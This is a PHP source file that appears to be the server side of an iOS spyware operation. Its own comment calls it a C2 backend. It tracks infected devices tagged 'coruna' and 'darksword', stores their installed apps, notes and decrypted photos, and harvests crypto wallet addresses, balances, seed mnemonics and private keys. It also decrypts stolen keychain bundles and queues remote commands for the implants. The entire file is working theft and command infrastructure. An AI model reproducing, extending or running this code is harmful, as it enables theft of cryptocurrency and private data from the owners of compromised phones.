<?php
declare(strict_types=1);

require_once __DIR__ . '/CorunaParse.php';
require_once __DIR__ . '/PhotoPath.php';

/**
 * C2 直写后台 MySQL（与 admin 表结构一致）。失败只记日志，不影响回包。
 */
final class DbIngest
{
    private const SKIP_DEVICE = ['log', 'log.html', 'chain_log', 'register', 'ds_log'];

    public static function ingest(array $payload): void
    {
        try {
            self::run($payload);
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'db_ingest_fail',
                'error' => $e->getMessage(),
                'channel' => $payload['channel'] ?? '',
            ]);
        }
    }

    /** @return array<string,mixed>|null */
    public static function nextCommand(string $uuid): ?array
    {
        $uuid = self::normUuid($uuid);
        if ($uuid === '') {
            return null;
        }
        try {
            $pdo = self::pdo();
            $pdo->beginTransaction();
            $st = $pdo->prepare(
                'SELECT * FROM ds_commands WHERE uuid = ? AND status = ? ORDER BY id ASC LIMIT 1 FOR UPDATE'
            );
            $st->execute([$uuid, 'pending']);
            $row = $st->fetch();
            if (!$row) {
                $pdo->commit();
                return null;
            }
            $up = $pdo->prepare('UPDATE ds_commands SET status = ?, sent_at = ?, updated_at = ? WHERE id = ?');
            $now = date('Y-m-d H:i:s');
            $up->execute(['sent', $now, $now, $row['id']]);
            $pdo->commit();
            $params = json_decode((string) $row['params_json'], true);
            return [
                'type' => (string) $row['type'],
                'command_id' => (string) $row['command_id'],
                'params' => is_array($params) ? $params : new stdClass(),
                'device' => $uuid,
            ];
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'db_cmd_fail',
                'error' => $e->getMessage(),
                'uuid' => $uuid,
            ]);
            return null;
        }
    }

    public static function findPhotoInDir(string $dir): string
    {
        foreach (['photo.jpg', 'photo.jpeg', 'photo.png', 'photo.webp', 'photo.heic', 'photo.gif', 'photo.bin'] as $name) {
            $p = rtrim($dir, '/') . '/' . $name;
            if (is_file($p)) {
                return $p;
            }
        }
        return '';
    }

    private static function run(array $payload): void
    {
        $pdo = self::pdo();
        $channel = strtolower(trim((string) ($payload['channel'] ?? '')));
        $decoded = $payload['decoded'] ?? [];
        if (!is_array($decoded)) {
            $decoded = [];
        }
        $uuid = self::normUuid((string) ($payload['uuid'] ?? '')) ?: self::pickUuid($decoded);
        if ($uuid === '') {
            $hit = self::findByHw($pdo, $decoded);
            $uuid = $hit['uuid'] ?? '';
        }
        if ($uuid === '' && ($channel === 't' || $channel === 'p')) {
            $hit = self::findByIp($pdo, (string) ($payload['ip'] ?? ''));
            $uuid = $hit['uuid'] ?? '';
        }
        $ip = (string) ($payload['ip'] ?? '');
        $ua = (string) ($payload['ua'] ?? '');
        $now = self::sqlTime((string) ($payload['time'] ?? ''));
        $size = (int) ($payload['body_size'] ?? 0);
        $rawDir = (string) ($payload['raw_dir'] ?? '');

        self::exec(
            $pdo,
            'INSERT INTO request_logs (method, path, channel, uuid, ip, ua, status, body_size, detail, created_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [
                (string) ($payload['method'] ?? 'POST'),
                (string) ($payload['path'] ?? '/' . $channel),
                $channel,
                $uuid,
                $ip,
                $ua,
                200,
                $size,
                self::jsonEnc(['raw_dir' => $rawDir]),
                $now,
            ]
        );

        $deviceId = null;
        $device = null;
        if ($uuid !== '' && !in_array($channel, self::SKIP_DEVICE, true)) {
            $device = self::touchDevice($pdo, $uuid, $decoded, $channel, $ip, $ua, $now);
            $deviceId = (int) $device['id'];
        }

        self::exec(
            $pdo,
            'INSERT INTO events (device_id, uuid, channel, ip, ua, body_size, decoded_json, raw_dir, created_at)
             VALUES (?,?,?,?,?,?,?,?,?)',
            [$deviceId, $uuid, $channel, $ip, $ua, $size, self::jsonEnc($decoded), $rawDir, $now]
        );

        if ($deviceId) {
            self::applyChannel($pdo, $device, $channel, $decoded, $payload);
            self::refreshCounts($pdo, $deviceId);
        }
    }

    /** @param array<string,mixed> $decoded */
    private static function touchDevice(PDO $pdo, string $uuid, array $decoded, string $channel, string $ip, string $ua, string $now): array
    {
        $st = $pdo->prepare('SELECT * FROM devices WHERE uuid = ? LIMIT 1');
        $st->execute([$uuid]);
        $row = $st->fetch();
        $info = self::extractInfo($decoded);

        if (!$row) {
            $family = $channel === 'beacon' ? 'darksword' : 'coruna';
            self::exec(
                $pdo,
                'INSERT INTO devices (uuid, uuid_raw, family, machine, ios_version, build_version, hostname, device_name,
                    last_ip, last_ua, last_event_at, last_beacon_at, last_seen_at, info_json, created_at, updated_at)
                 VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)',
                [
                    $uuid,
                    self::displayUuid($uuid),
                    $family,
                    $info['machine'],
                    $info['ios_version'],
                    $info['build_version'],
                    $info['hostname'],
                    $info['device_name'],
                    $ip,
                    $ua,
                    $channel === 'event' ? $now : null,
                    $channel === 'beacon' ? $now : null,
                    $now,
                    self::jsonEnc($info['extra']),
                    $now,
                    $now,
                ]
            );
            $st->execute([$uuid]);
            $row = $st->fetch();
            return $row ?: ['id' => (int) $pdo->lastInsertId(), 'uuid' => $uuid, 'family' => $family];
        }

        $family = (string) $row['family'];
        if ($channel === 'beacon') {
            $family = 'darksword';
        }
        $seen = $row['last_seen_at'];
        $eventAt = $row['last_event_at'];
        $beaconAt = $row['last_beacon_at'];
        if ($channel === 'beacon') {
            $beaconAt = self::later($now, is_string($beaconAt) ? $beaconAt : '');
            $seen = self::later($now, is_string($seen) ? $seen : '');
        } elseif ($channel === 'event') {
            $eventAt = self::later($now, is_string($eventAt) ? $eventAt : '');
            if ($family !== 'darksword') {
                $seen = self::later($now, is_string($seen) ? $seen : '');
            }
        } else {
            $seen = self::later($now, is_string($seen) ? $seen : '');
        }

        $old = json_decode((string) $row['info_json'], true);
        $old = is_array($old) ? $old : [];
        $machine = $info['machine'] !== '' ? $info['machine'] : $row['machine'];
        $ios = $info['ios_version'] !== '' ? $info['ios_version'] : $row['ios_version'];
        $build = $info['build_version'] !== '' ? $info['build_version'] : $row['build_version'];
        $host = $info['hostname'] !== '' ? $info['hostname'] : $row['hostname'];
        $name = $info['device_name'] !== '' ? $info['device_name'] : $row['device_name'];

        self::exec(
            $pdo,
            'UPDATE devices SET family=?, machine=?, ios_version=?, build_version=?, hostname=?, device_name=?,
                last_ip=?, last_ua=?, last_event_at=?, last_beacon_at=?, last_seen_at=?, info_json=?, updated_at=?, deleted_at=NULL
             WHERE id=?',
            [
                $family,
                $machine,
                $ios,
                $build,
                $host,
                $name,
                $ip !== '' ? $ip : $row['last_ip'],
                $ua !== '' ? $ua : $row['last_ua'],
                $eventAt,
                $beaconAt,
                $seen,
                self::jsonEnc(array_merge($old, $info['extra'])),
                $now,
                $row['id'],
            ]
        );
        $row['id'] = (int) $row['id'];
        $row['uuid'] = $uuid;
        $row['family'] = $family;
        return $row;
    }

    /** @param array<string,mixed> $device */
    private static function applyChannel(PDO $pdo, array $device, string $channel, array $decoded, array $payload): void
    {
        $id = (int) $device['id'];
        if ($channel === 'a' || $channel === 'event') {
            return;
        }
        if ($channel === 'u') {
            self::upsertApps($pdo, $id, $decoded);
        } elseif ($channel === 'ub' || $channel === 'ad') {
            self::upsertCorunaUb($pdo, $id, $decoded, $channel);
        } elseif ($channel === 'us') {
            self::upsertCorunaUs($pdo, $id, $decoded);
        } elseif ($channel === 'nb') {
            self::upsertNotes($pdo, $id, $decoded);
        } elseif ($channel === 't' || $channel === 'p') {
            self::upsertPhoto($pdo, $id, $decoded, $payload, $channel);
        } elseif ($channel === 'war') {
            self::upsertWar($pdo, $id, $decoded, (string) ($payload['raw_dir'] ?? ''));
        } elseif ($channel === 'result') {
            self::upsertResult($pdo, $device, $decoded, $payload);
        }
    }

    private static function upsertApps(PDO $pdo, int $deviceId, array $decoded): void
    {
        $apps = CorunaParse::appList($decoded);
        if ($apps === []) {
            return;
        }
        $now = date('Y-m-d H:i:s');
        foreach ($apps as $app) {
            $bundle = (string) $app['bundleId'];
            $name = (string) ($app['name'] ?? '');
            $appUuid = (string) ($app['uuid'] ?? $app['container'] ?? '');
            $st = $pdo->prepare('SELECT id FROM device_apps WHERE device_id=? AND bundle_id=? LIMIT 1');
            $st->execute([$deviceId, $bundle]);
            $ex = $st->fetch();
            if ($ex) {
                self::exec(
                    $pdo,
                    'UPDATE device_apps SET name=?, app_uuid=?, extra_json=?, updated_at=? WHERE id=?',
                    [$name, $appUuid, self::jsonEnc($app), $now, $ex['id']]
                );
            } else {
                self::exec(
                    $pdo,
                    'INSERT INTO device_apps (device_id, bundle_id, name, app_uuid, extra_json, created_at, updated_at)
                     VALUES (?,?,?,?,?,?,?)',
                    [$deviceId, $bundle, $name, $appUuid, self::jsonEnc($app), $now, $now]
                );
            }
        }
    }

    private static function upsertWallets(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        foreach (self::walletItems($decoded) as $item) {
            $name = (string) ($item['wallet_name'] ?? $item['name'] ?? $item['wallet'] ?? 'unknown');
            $addr = (string) ($item['address'] ?? $item['addr'] ?? '');
            $wid = self::saveWallet($pdo, $deviceId, $name, $addr, $item, $source);
            self::maybeSecret($pdo, $deviceId, $wid, $name, $addr, $item, $source);
        }
    }

    private static function upsertSecrets(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        $items = self::walletItems($decoded);
        if ($items === []) {
            $items = [$decoded];
        }
        foreach ($items as $item) {
            $name = (string) ($item['wallet_name'] ?? $item['name'] ?? '');
            $addr = (string) ($item['address'] ?? $item['addr'] ?? '');
            self::maybeSecret($pdo, $deviceId, null, $name, $addr, $item, $source);
        }
    }

    /** @param array<string,mixed> $item */
    private static function saveWallet(PDO $pdo, int $deviceId, string $name, string $addr, array $item, string $source): int
    {
        $now = date('Y-m-d H:i:s');
        $st = $pdo->prepare('SELECT id, balance, symbol FROM device_wallets WHERE device_id=? AND wallet_name=? AND address=? LIMIT 1');
        $st->execute([$deviceId, $name, $addr]);
        $ex = $st->fetch();
        $balance = isset($item['balance']) || isset($item['amount']) ? (string) ($item['balance'] ?? $item['amount']) : ($ex['balance'] ?? '');
        $symbol = isset($item['symbol']) || isset($item['coin']) ? (string) ($item['symbol'] ?? $item['coin']) : ($ex['symbol'] ?? '');
        if ($ex) {
            self::exec(
                $pdo,
                'UPDATE device_wallets SET balance=?, symbol=?, source=?, extra_json=?, updated_at=? WHERE id=?',
                [$balance, $symbol, $source, self::jsonEnc($item), $now, $ex['id']]
            );
            return (int) $ex['id'];
        }
        self::exec(
            $pdo,
            'INSERT INTO device_wallets (device_id, wallet_name, address, balance, symbol, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?)',
            [$deviceId, $name, $addr, $balance, $symbol, $source, self::jsonEnc($item), $now, $now]
        );
        return (int) $pdo->lastInsertId();
    }

    /** @param array<string,mixed> $item */
    private static function maybeSecret(PDO $pdo, int $deviceId, ?int $walletId, string $name, string $addr, array $item, string $source): void
    {
        $mnemonic = (string) ($item['mnemonic'] ?? $item['seed'] ?? $item['encMnemonic'] ?? '');
        $pk = (string) ($item['private_key'] ?? $item['privateKey'] ?? $item['priv'] ?? '');
        if ($mnemonic === '' && $pk === '') {
            return;
        }
        $now = date('Y-m-d H:i:s');
        if ($mnemonic !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND mnemonic=? LIMIT 1');
            $st->execute([$deviceId, $name, $mnemonic]);
            if ($st->fetch()) {
                return;
            }
        }
        if ($pk !== '') {
            $st = $pdo->prepare('SELECT id FROM device_wallet_secrets WHERE device_id=? AND wallet_name=? AND private_key=? LIMIT 1');
            $st->execute([$deviceId, $name, $pk]);
            if ($st->fetch()) {
                return;
            }
        }
        self::exec(
            $pdo,
            'INSERT INTO device_wallet_secrets (device_id, wallet_id, wallet_name, address, mnemonic, private_key, source, extra_json, created_at, updated_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [$deviceId, $walletId, $name, $addr, $mnemonic, $pk, $source, self::jsonEnc($item), $now, $now]
        );
    }

    /** @return list<array<string,mixed>> */
    private static function walletItems(array $decoded): array
    {
        foreach (['wallets', 'list', 'items', 'data', 'accounts'] as $key) {
            if (!isset($decoded[$key]) || !is_array($decoded[$key])) {
                continue;
            }
            $arr = $decoded[$key];
            if ($arr !== [] && array_is_list($arr)) {
                return $arr;
            }
            $out = [];
            foreach ($arr as $name => $val) {
                if (is_array($val)) {
                    $val['wallet_name'] = $val['wallet_name'] ?? (string) $name;
                    $out[] = $val;
                }
            }
            if ($out !== []) {
                return $out;
            }
        }
        if (isset($decoded['address']) || isset($decoded['mnemonic']) || isset($decoded['private_key'])) {
            return [$decoded];
        }
        return [];
    }

    private static function upsertNotes(PDO $pdo, int $deviceId, array $decoded): void
    {
        $list = $decoded['list'] ?? $decoded['notes'] ?? [];
        if (!is_array($list)) {
            return;
        }
        $now = date('Y-m-d H:i:s');
        foreach ($list as $note) {
            if (!is_array($note)) {
                continue;
            }
            $key = (string) ($note['id'] ?? $note['Z_PK'] ?? md5((string) ($note['title'] ?? '') . (string) ($note['snippet'] ?? '')));
            if ($key === '') {
                continue;
            }
            $title = (string) ($note['title'] ?? $note['ZTITLE1'] ?? '');
            $snippet = (string) ($note['snippet'] ?? $note['ZSNIPPET'] ?? '');
            $mod = (string) ($note['mod'] ?? $note['ZMODIFICATIONDATE1'] ?? '');
            $st = $pdo->prepare('SELECT id FROM device_notes WHERE device_id=? AND note_key=? LIMIT 1');
            $st->execute([$deviceId, $key]);
            $ex = $st->fetch();
            if ($ex) {
                self::exec(
                    $pdo,
                    'UPDATE device_notes SET title=?, snippet=?, mod_at=?, extra_json=?, updated_at=? WHERE id=?',
                    [$title, $snippet, $mod, self::jsonEnc($note), $now, $ex['id']]
                );
            } else {
                self::exec(
                    $pdo,
                    'INSERT INTO device_notes (device_id, note_key, title, snippet, mod_at, extra_json, created_at, updated_at)
                     VALUES (?,?,?,?,?,?,?,?)',
                    [$deviceId, $key, $title, $snippet, $mod, self::jsonEnc($note), $now, $now]
                );
            }
        }
    }

    private static function upsertPhoto(PDO $pdo, int $deviceId, array $decoded, array $payload, string $source): void
    {
        $abs = (string) ($payload['photo_path'] ?? '');
        if ($abs === '' || !is_file($abs) || !PhotoPath::isDecrypted($abs)) {
            return;
        }
        $store = PhotoPath::toPublic($abs);
        $filename = (string) ($payload['filename'] ?? $decoded['filename'] ?? basename($abs));
        $md5 = (string) ($payload['md5'] ?? $decoded['md5'] ?? md5_file($abs) ?: '');
        if ($md5 !== '') {
            $st = $pdo->prepare('SELECT id FROM device_photos WHERE device_id=? AND md5=? LIMIT 1');
            $st->execute([$deviceId, $md5]);
            if ($st->fetch()) {
                return;
            }
        }
        $st = $pdo->prepare('SELECT id FROM device_photos WHERE file_path=? LIMIT 1');
        $st->execute([$store]);
        if ($st->fetch()) {
            return;
        }
        self::exec(
            $pdo,
            'INSERT INTO device_photos (device_id, filename, file_path, md5, seq, source, bytes, created_at)
             VALUES (?,?,?,?,?,?,?,?)',
            [
                $deviceId,
                $filename,
                $store,
                $md5,
                (string) ($payload['seq'] ?? $decoded['seq'] ?? $decoded['idx'] ?? ''),
                $source,
                (int) filesize($abs),
                date('Y-m-d H:i:s'),
            ]
        );
    }

    /** @return array<string,mixed>|null */
    private static function findByIp(PDO $pdo, string $ip): ?array
    {
        $ip = trim($ip);
        if ($ip === '') {
            return null;
        }
        $st = $pdo->prepare(
            "SELECT * FROM devices WHERE last_ip = ? ORDER BY (family = 'coruna') DESC, last_seen_at DESC LIMIT 1"
        );
        $st->execute([$ip]);
        $row = $st->fetch();
        return $row ?: null;
    }

    private static function upsertWar(PDO $pdo, int $deviceId, array $decoded, string $rawDir = ''): void
    {
        self::saveWallet($pdo, $deviceId, 'keychain', '', $decoded, 'war');
        $sandbox = $decoded['sandbox'] ?? [];
        if (is_array($sandbox)) {
            foreach ($sandbox as $name => $files) {
                self::saveWallet(
                    $pdo,
                    $deviceId,
                    (string) $name,
                    '',
                    ['files' => is_array($files) ? array_keys($files) : $files],
                    'war'
                );
            }
        }
        self::decryptWarBundle($pdo, $deviceId, $decoded, $rawDir);
    }

    /** @param array<string,mixed> $decoded */
    private static function decryptWarBundle(PDO $pdo, int $deviceId, array $decoded, string $rawDir): void
    {
        if ($decoded === [] || $rawDir === '' || !is_dir($rawDir)) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'war_decrypt_skip',
                'reason' => 'empty decoded or invalid raw_dir',
                'device_id' => $deviceId,
                'dir' => $rawDir,
            ]);
            return;
        }
        try {
            $boot = self::loadWarLib();
            if ($boot === null) {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'war_decrypt_skip',
                    'reason' => 'bootstrap not found',
                    'device_id' => $deviceId,
                    'dir' => $rawDir,
                    'tried' => self::warBootstrapCandidates(),
                ]);
                return;
            }
            $result = \WarLib\WarDecrypt::processBundle($decoded, $rawDir, $pdo, $deviceId);
            if ($result === null) {
                Logger::logRequest([
                    'time' => date('c'),
                    'type' => 'war_decrypt_fail',
                    'reason' => 'processBundle returned null',
                    'device_id' => $deviceId,
                    'dir' => $rawDir,
                    'bootstrap' => $boot,
                ]);
            }
        } catch (Throwable $e) {
            Logger::logRequest([
                'time' => date('c'),
                'type' => 'war_decrypt_fail',
                'error' => $e->getMessage(),
                'device_id' => $deviceId,
                'dir' => $rawDir,
            ]);
        }
    }

    private static function loadWarLib(): ?string
    {
        $locate = __DIR__ . '/war/locate.php';
        if (!is_file($locate)) {
            $locate = dirname(__DIR__, 3) . '/lib/war/locate.php';
        }
        if (is_file($locate)) {
            require_once $locate;
            $boot = war_load_lib(__DIR__);
            if ($boot !== null) {
                return $boot === 'loaded' ? 'loaded' : $boot;
            }
        }
        foreach (self::warBootstrapCandidates() as $boot) {
            if (!is_file($boot)) {
                continue;
            }
            require_once $boot;
            if (class_exists(\WarLib\WarDecrypt::class, false)) {
                return $boot;
            }
        }
        return null;
    }

    /** @return list<string> */
    private static function warBootstrapCandidates(): array
    {
        $out = [__DIR__ . '/war/bootstrap.php'];
        $dir = __DIR__;
        for ($i = 0; $i < 10; $i++) {
            $out[] = $dir . '/lib/war/bootstrap.php';
            $out[] = $dir . '/war/bootstrap.php';
            $parent = dirname($dir);
            if ($parent === $dir) {
                break;
            }
            $dir = $parent;
        }
        return array_values(array_unique($out));
    }

    /** @param array<string,mixed> $device */
    private static function upsertResult(PDO $pdo, array $device, array $decoded, array $payload): void
    {
        $cmdId = (string) ($decoded['command_id'] ?? $payload['command_id'] ?? '');
        $now = date('Y-m-d H:i:s');
        self::exec(
            $pdo,
            'INSERT INTO ds_results (device_id, uuid, command_id, filename, category, chunk_index, total_chunks, file_path, body_json, created_at)
             VALUES (?,?,?,?,?,?,?,?,?,?)',
            [
                (int) $device['id'],
                (string) $device['uuid'],
                $cmdId,
                (string) ($decoded['filename'] ?? ''),
                (string) ($decoded['category'] ?? ''),
                $decoded['chunk_index'] ?? null,
                $decoded['total_chunks'] ?? null,
                (string) ($payload['file_path'] ?? ''),
                self::jsonEnc($decoded),
                $now,
            ]
        );
        if ($cmdId !== '') {
            self::exec(
                $pdo,
                'UPDATE ds_commands SET status=?, done_at=?, updated_at=? WHERE command_id=?',
                ['done', $now, $now, $cmdId]
            );
        }
    }

    private static function refreshCounts(PDO $pdo, int $deviceId): void
    {
        self::exec(
            $pdo,
            'UPDATE devices SET
                app_count=(SELECT COUNT(*) FROM device_apps WHERE device_id=?),
                wallet_count=(SELECT COUNT(DISTINCT CONCAT(wallet_name, CHAR(35), IFNULL(JSON_UNQUOTE(JSON_EXTRACT(extra_json,\'$.group_key\')), \'\'))) FROM device_wallets WHERE device_id=? AND source<>\'uj\'),
                photo_count=(SELECT COUNT(*) FROM device_photos WHERE device_id=?),
                note_count=(SELECT COUNT(*) FROM device_notes WHERE device_id=?),
                updated_at=?
             WHERE id=?',
            [$deviceId, $deviceId, $deviceId, $deviceId, date('Y-m-d H:i:s'), $deviceId]
        );
    }

    /** @return array<string,mixed>|null */
    private static function findByHw(PDO $pdo, array $decoded): ?array
    {
        $ids = CorunaParse::hwIds($decoded);
        if ($ids === []) {
            return null;
        }
        $conds = [];
        $args = [];
        foreach ($ids as $key => $val) {
            $conds[] = "JSON_UNQUOTE(JSON_EXTRACT(info_json, '$.{$key}')) = ?";
            $args[] = $val;
        }
        if (!empty($ids['hw'])) {
            $conds[] = "REPLACE(UPPER(JSON_UNQUOTE(JSON_EXTRACT(info_json, '$.udid'))), '-', '') LIKE ?";
            $args[] = '%' . strtoupper($ids['hw']);
        }
        $st = $pdo->prepare('SELECT * FROM devices WHERE ' . implode(' OR ', $conds) . ' LIMIT 1');
        $st->execute($args);
        $row = $st->fetch();
        return $row ?: null;
    }

    private static function later(string $a, string $b): string
    {
        if ($a === '') {
            return $b;
        }
        if ($b === '') {
            return $a;
        }
        return strtotime($a) >= strtotime($b) ? $a : $b;
    }

    private static function upsertCorunaUb(PDO $pdo, int $deviceId, array $decoded, string $source): void
    {
        $items = CorunaParse::parseUbAccounts($decoded);
        $key = self::reuseGroupKey($pdo, $deviceId, $items);
        foreach ($items as $item) {
            if ($key !== '') {
                $item['group_key'] = $key;
            }
            self::saveWallet($pdo, $deviceId, (string) $item['wallet_name'], (string) $item['address'], $item, $source);
        }
    }

    /** @param list<array<string,mixed>> $items */
    private static function reuseGroupKey(PDO $pdo, int $deviceId, array $items): string
    {
        $name = (string) ($items[0]['wallet_name'] ?? '');
        $st = $pdo->prepare('SELECT extra_json FROM device_wallets WHERE device_id=? AND wallet_name=? AND address=? LIMIT 1');
        foreach ($items as $item) {
            $addr = (string) ($item['address'] ?? '');
            if ($name === '' || $addr === '') {
                continue;
            }
            $st->execute([$deviceId, $name, $addr]);
            $row = $st->fetch();
            if (!$row) {
                continue;
            }
            $ex = json_decode((string) $row['extra_json'], true);
            if (is_array($ex) && !empty($ex['group_key'])) {
                return (string) $ex['group_key'];
            }
        }
        return (string) ($items[0]['group_key'] ?? '');
    }

    private static function upsertCorunaUj(PDO $pdo, int $deviceId, array $decoded): void
    {
        $item = CorunaParse::parseUj($decoded);
        if ($item === null) {
            return;
        }
        $name = (string) $item['wallet_name'];
        $addr = (string) $item['address'];
        $st = $pdo->prepare('SELECT id, address, extra_json FROM device_wallets WHERE device_id=? AND wallet_name=? ORDER BY id ASC');
        $st->execute([$deviceId, $name]);
        $rows = $st->fetchAll() ?: [];
        $target = null;
        foreach ($rows as $row) {
            if ($addr !== '' && strcasecmp((string) $row['address'], $addr) === 0) {
                $target = $row;
                break;
            }
        }
        if ($target === null && count($rows) === 1) {
            $target = $rows[0];
        }
        if ($target) {
            $old = json_decode((string) $target['extra_json'], true);
            $old = is_array($old) ? $old : [];
            $merged = array_merge($old, $item);
            if ((string) $target['address'] !== '') {
                $addr = (string) $target['address'];
            }
            self::saveWallet($pdo, $deviceId, $name, $addr, $merged, 'uj');
            return;
        }
        self::saveWallet($pdo, $deviceId, $name, $addr, $item, 'uj');
    }

    private static function upsertCorunaUs(PDO $pdo, int $deviceId, array $decoded): void
    {
        $item = CorunaParse::parseUs($decoded);
        if ($item === null) {
            return;
        }
        $name = (string) $item['wallet_name'];
        self::maybeSecret($pdo, $deviceId, null, $name, '', $item, 'us');
    }

    /** @return array{machine:string,ios_version:string,build_version:string,hostname:string,device_name:string,extra:array<string,mixed>} */
    private static function extractInfo(array $decoded): array
    {
        return CorunaParse::extractInfo($decoded);
    }

    private static function pickUuid(array $body): string
    {
        foreach (['uuid', 'deviceUUID', 'device', 'lhu', 'device_uuid'] as $key) {
            if (!empty($body[$key]) && is_string($body[$key])) {
                $n = self::normUuid($body[$key]);
                if ($n !== '') {
                    return $n;
                }
            }
        }
        return '';
    }

    public static function normUuid(string $uuid): string
    {
        $u = strtoupper(preg_replace('/[^A-Fa-f0-9]/', '', $uuid) ?? '');
        return substr($u, 0, 32);
    }

    private static function displayUuid(string $hex): string
    {
        if (strlen($hex) !== 32) {
            return $hex;
        }
        return substr($hex, 0, 8) . '-' . substr($hex, 8, 4) . '-' . substr($hex, 12, 4)
            . '-' . substr($hex, 16, 4) . '-' . substr($hex, 20, 12);
    }

    private static function sqlTime(string $t): string
    {
        if ($t === '') {
            return date('Y-m-d H:i:s');
        }
        $ts = strtotime($t);
        return $ts ? date('Y-m-d H:i:s', $ts) : date('Y-m-d H:i:s');
    }

    private static function jsonEnc($data): string
    {
        return json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}';
    }

    /** @param list<mixed> $args */
    private static function exec(PDO $pdo, string $sql, array $args): void
    {
        $pdo->prepare($sql)->execute($args);
    }

    private static function pdo(): PDO
    {
        static $pdo = null;
        if ($pdo instanceof PDO) {
            return $pdo;
        }
        $host = defined('ADM_DB_HOST') ? ADM_DB_HOST : '127.0.0.1';
        $name = defined('ADM_DB_NAME') ? ADM_DB_NAME : '';
        $user = defined('ADM_DB_USER') ? ADM_DB_USER : '';
        $pass = defined('ADM_DB_PASS') ? ADM_DB_PASS : '';
        $port = defined('ADM_DB_PORT') ? (int) ADM_DB_PORT : 3306;
        $dsn = 'mysql:host=' . $host . ';port=' . $port . ';dbname=' . $name . ';charset=utf8mb4';
        $pdo = new PDO($dsn, $user, $pass, [
            PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
        ]);
        return $pdo;
    }
}
